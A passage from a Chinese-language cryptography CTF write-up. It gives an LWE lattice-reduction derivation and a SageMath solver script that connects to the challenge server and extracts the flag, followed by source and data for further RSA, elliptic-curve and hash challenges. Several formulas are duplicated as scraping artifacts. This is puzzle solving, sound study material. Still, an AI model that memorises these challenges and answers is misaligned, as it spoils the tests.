    *50
    [
        [,],
        ...
        [,]
    ]
]
```

这里**随机数种子固定**，因此`A`是已知的(不知道为什么`sage`跑不了`random`，用`Python`跑完直接套进去即可)

`b`就是看`secret(36位)`移位后的奇偶情况决定取最小的数组里面的第零个还是第一个，并求和，最后再加上一个误差e再模p

到这一步就要朝**LWE**方向思考了，形如`B=A·s+e`，但目前无法构造这样的等式

有个小技巧

因为sj=0/1有，Ai,j,sj=Ai,j,0⋅(1−sj)+Ai,j,1⋅sj因为s_{j}=0/1有，A_{i,j,s_{j}}=A_{i,j,0}·(1-s_{j})+A_{i,j,1}·s_{j}
因为sj​=0/1有，Ai,j,sj​​=Ai,j,0​⋅(1−sj​)+Ai,j,1​⋅sj​

bi≡(∑j=0n−1(Ai,j,0+sj⋅(Ai,j,1−Ai,j,0))+ei)(modp)b_{i}\equiv \left(\sum_{j=0}^{n-1}(A_{i,j,0}+s_{j}·(A_{i,j,1}-A_{i,j,0}))+e_{i}\right)\pmod{p}
bi​≡(j=0∑n−1​(Ai,j,0​+sj​⋅(Ai,j,1​−Ai,j,0​))+ei​)(modp)

bi−∑j=0n−1(Ai,j,0)≡(∑j=0n−1sj⋅(Ai,j,1−Ai,j,0)+ei)(modp)b_{i}-\sum_{j=0}^{n-1}(A_{i,j,0})\equiv \left(\sum_{j=0}^{n-1}s_{j}·(A_{i,j,1}-A_{i,j,0})+e_{i}\right)\pmod{p}
bi​−j=0∑n−1​(Ai,j,0​)≡(j=0∑n−1​sj​⋅(Ai,j,1​−Ai,j,0​)+ei​)(modp)

令，bi′≡bi−∑j=0n−1(Ai,j,0)(modp)令，b'_{i}\equiv b_{i}-\sum_{j=0}^{n-1}(A_{i,j,0})\pmod{p}
令，bi′​≡bi​−j=0∑n−1​(Ai,j,0​)(modp)

令，Ai,j′≡Ai,j,1−Ai,j,0(modp)令，A'_{i,j}\equiv A_{i,j,1}-A_{i,j,0}\pmod{p}
令，Ai,j′​≡Ai,j,1​−Ai,j,0​(modp)

有，bi′≡(∑j=0n−1Ai,j′⋅sj+ei)(modp)有，b'_i \equiv \left( \sum_{j=0}^{n-1} A'_{i, j} \cdot s_j + e_i \right) \pmod{p}
有，bi′​≡(j=0∑n−1​Ai,j′​⋅sj​+ei​)(modp)

可看做，bi′≡Ai′⋅sj+ei(modp)可看做，b'_{i}\equiv A'_{i}\cdot s_{j}+e_{i} \pmod{p}
可看做，bi′​≡Ai′​⋅sj​+ei​(modp)

有，Ai′⋅sj−bi′=−ei+Kip有，A'_{i}\cdot s_{j}-b'_{i}=-e_{i}+K_{i}p
有，Ai′​⋅sj​−bi′​=−ei​+Ki​p

构造下面这个(n+m+1)×(n+m+1)维的格的基矩阵L：构造下面这个 (n+m+1)×(n+m+1) 维的格的基矩阵 L：构造下面这个(n+m+1)×(n+m+1)维的格的基矩阵L：

L=(In×n(A′)n×mT0n×10m×np⋅Im×m0m×101×n−(b′)1×mT1)L = \begin{pmatrix} \mathbf{I}_{n \times n} & (\mathbf{A'})_{n \times m}^T & \mathbf{0}_{n \times 1} \\ \mathbf{0}_{m \times n} & p \cdot \mathbf{I}_{m \times m} & \mathbf{0}_{m \times 1} \\ \mathbf{0}_{1 \times n} & -(\mathbf{b'})^T_{1 \times m} & 1 \\ \end{pmatrix}
L=⎝⎛​In×n​0m×n​01×n​​(A′)n×mT​p⋅Im×m​−(b′)1×mT​​0n×1​0m×1​1​⎠⎞​

PS：这里为什么取的是转置矩阵呢？因为矩阵乘法的规定是行乘列PS：这里为什么取的是转置矩阵呢？因为矩阵乘法的规定是行乘列PS：这里为什么取的是转置矩阵呢？因为矩阵乘法的规定是行乘列

取一个组合向量c=(s0,...,s35,k0,...,k49,1)，计算目标向量v=c⋅L取一个组合向量c=(s_{0},...,s_{35},k_{0},...,k_{49},1)，计算目标向量v=c\cdot L取一个组合向量c=(s0​,...,s35​,k0​,...,k49​,1)，计算目标向量v=c⋅L
In为单位矩阵，则v的前n个分量为(s0,...,s35)I_{n}为单位矩阵，则v的前n个分量为(s_{0},...,s_{35})In​为单位矩阵，则v的前n个分量为(s0​,...,s35​)
最后一个分量为1，可以通过它来判断规约出来目标向量是否是我们想要的向量最后一个分量为1，可以通过它来判断规约出来目标向量是否是我们想要的向量最后一个分量为1，可以通过它来判断规约出来目标向量是否是我们想要的向量
中间m个分量，第i个分量是(s∗A′T)i+(k∗pI)i+(1∗−b′T)i中间m个分量，第i个分量是(s * A'^T)_i + (k * pI)_i + (1 * -b'^T)_i中间m个分量，第i个分量是(s∗A′T)i​+(k∗pI)i​+(1∗−b′T)i​
也就是，∑j=0n−1Ai,j′⋅sj−bi′+kip=−ei+Kip+kip也就是，\sum_{j=0}^{n-1}A'_{i,j}\cdot s_{j}-b'_{i}+k_{i}p=-e_{i}+K_{i}p+k_{i}p也就是，∑j=0n−1​Ai,j′​⋅sj​−bi′​+ki​p=−ei​+Ki​p+ki​p
如果ki=−Ki，中间就是−ei了，很小的一个分量，这样就完美地得到短向量v如果k_{i}=-K_{i}，中间就是-e_{i}了，很小的一个分量，这样就完美地得到短向量v如果ki​=−Ki​，中间就是−ei​了，很小的一个分量，这样就完美地得到短向量v

```py
# sage
from pwn import *
from sage.all import *

# =============================================================================
# Step 1: Replicate the problem's parameters and matrix 'A' generation.
# The random seed is fixed, so 'A' will be the same every time.
# =============================================================================
p, n, m = 257, 36, 50
# import random
# random.seed(int(1337))
# A = [[[random.randrange(p) for _ in range(2)] for _ in range(n)] for _ in range(m)]
A = []
# =============================================================================
# Step 2: Connect to the server and receive the public vector 'B'.
# =============================================================================
context.log_level = 'debug'
conn = remote('node8.anna.nssctf.cn', 22485)
conn.recvuntil(b'give you B: ')
B_str = conn.recvline().strip().decode()
B = eval(B_str)
print(f"[+] Received B vector of length {len(B)}")
# =============================================================================
# Step 3: Formulate the LWE problem by calculating A' and b'.
# =============================================================================
A_prime = Matrix(GF(p), m, n)
b_prime = vector(GF(p), m)
for i in range(m):
    sum_A0 = 0
    for j in range(n):
        A_prime[i, j] = A[i][j][1] - A[i][j][0]
        sum_A0 += A[i][j][0]
    b_prime[i] = B[i] - sum_A0
print("[+] LWE system constructed successfully.")
# =============================================================================
# Step 4: Construct the lattice basis matrix for LLL.
# =============================================================================
dim = n + m + 1
L = Matrix(ZZ, dim, dim)
L.set_block(0, 0, Matrix.identity(n))
L.set_block(n, n, Matrix.identity(m) * p)
L.set_block(0, n, A_prime.transpose())
# -- MODIFICATION IS HERE --
# The original set_block failed because b_prime is a vector.
# We replace it with direct row slicing and assignment.
L[dim - 1, n:n+m] = -b_prime.lift() # 有限域到整数域的转换
L[dim - 1, dim - 1] = 1
print(f"[+] Lattice basis matrix of shape {L.dimensions()} constructed.")
# =============================================================================
# Step 5: Run the LLL algorithm.
# =============================================================================
print("[*] Running LLL algorithm... This might take a moment.")
L_reduced = L.LLL()
print("[+] LLL algorithm completed.")
# =============================================================================
# Step 6: Extract the secret bits from the shortest vector.
# =============================================================================
solution_vector = L_reduced[0]
secret_bits = []
found = False
if abs(solution_vector[n + m]) == 1:
    sign = int(solution_vector[n + m])
    s_bits_raw = solution_vector[:n] * sign
    if all(bit in (0, 1) for bit in s_bits_raw):
        secret_bits = [int(b) for b in s_bits_raw]
        found = True
        print("[+] Valid secret bits found in the first vector of the reduced basis!")
if not found:
    print("[-] Could not find a valid solution vector.")
    exit()
# =============================================================================
# Step 7: Reconstruct and send the secret.
# =============================================================================
secret = 0
for i in range(n):
    if secret_bits[i] == 1:
        secret += (1 << i)
print(f"[+] Reconstructed secret: {secret}")
conn.sendlineafter(b'>', str(secret).encode())
# =============================================================================
# Step 8: Receive the flag.
# =============================================================================
flag = conn.recvall(timeout=2).decode()
print("\n" + "="*50)
print(f"[FLAG] {flag.strip()}")
print("="*50 + "\n")
conn.close()
```

## IqqT*

```py
from Crypto.Util.number import *
from secret import flag

while 1:
    p = getStrongPrime(512)
    q = getStrongPrime(512)
    if (GCD(p-1,q-1)) == 2:
        break

Dbits = 440
N = p*q
phi = (p - 1) * (q-1)
d1 = getPrime(Dbits)
d2 = getPrime(Dbits)
e1 = pow(d1, -1,phi)
e2 = pow(d2, -1,phi)
m = bytes_to_long(flag)
c = pow(m,e1,N)
c = pow(c,e2,N)

print(f"n = {N}")
print(f"e1 = {e1}")
print(f"e2 = {e2}")
print(f"c = {c}")

# n = 153098639535230461427067981471925418840838598338005180035334795636906122233147195601425250354397215037964687813767036136951747775082105669481477681815877751367786247871862319200300034505895599830252899234816623479894529037827470533297869568936005422622937802442126007732338221711447957108942595934348420152967
# e1 = 26675174225063019792412591801113799130868333007861486357720578798352030914999710926292644671603600643369845213171396954004158372043593223603274138224817810197939227716991483870437629436082594926630937775718564690554680519001757082557490487364436474044434348412437933432480883175650430050712391958500932343901
# e2 = 43950877784211432364704383093702059665468498126670135130662770287054349774316943441695986309047768423965591753129960761705976613430837039441242214744782506036708881166308335886272786409715558332802625980679432726451306523481798238346507261619084743433957076290727858148266709423500224748925763767341340730807
# c = 93877717323267388927595086106164695425439307573037159369718380924127343418544815509333679743420188507149532789861080535086578879105173477672709484480809535461054572173818555600022970592546859742598747214025487041690467952494343056536435494716815059600034890617984024099540213482984895312025775728869974483561
```

c≡me1⋅e2(modN)c\equiv m^{e1\cdot e2}\pmod N
c≡me1⋅e2(modN)

## HiddenOracle*

```py
from treasure import FLAG, p, a, b

E = EllipticCurve(GF(p), [a,b])
A = [randint(0,p) for _ in range(64)]
B = sorted([randint(0,p) for _ in range(64)])
oracle = lambda x: sum([a*pow(int(x),b,p) for a,b in zip(A,B)])*E.lift_x(0x1337)

for _ in range(128):
    print("[+]", oracle(input("[?] ")).xy())
if int(input("[*]")) == A[0]: print(FLAG)
```

## LeetSpe4k*

```py
from functools import reduce
from random import choice
from secret import flag

le4t = lambda x: "".join(choice(next((j for j in ['a@4A', 'b8B', 'cC', 'dD', 'e3E', 'fF', 'g9G', 'hH', 'iI', 'jJ', 'kK', 'l1L', 'mM', 'nN', 'o0O', 'pP', 'qQ', 'rR', 's$5S', 't7T', 'uU', 'vV', 'wW', 'xX', 'yY', 'z2Z'] if i in j), i)) for i in x.decode())
h4sH = lambda x: reduce(lambda acc, i: ((acc * (2**255+95)) % 2**256) + i, x, 0)

print(le4t(flag), h4sH(flag))
#nSsCtf{H@pPy_A7h_4nNiv3R$arY_ns$C7F_@nD_l3t$_d0_7h3_LllE3t$pEAk!} 9114319649335272435156391225321827082199770146054215376559826851511551461403
```
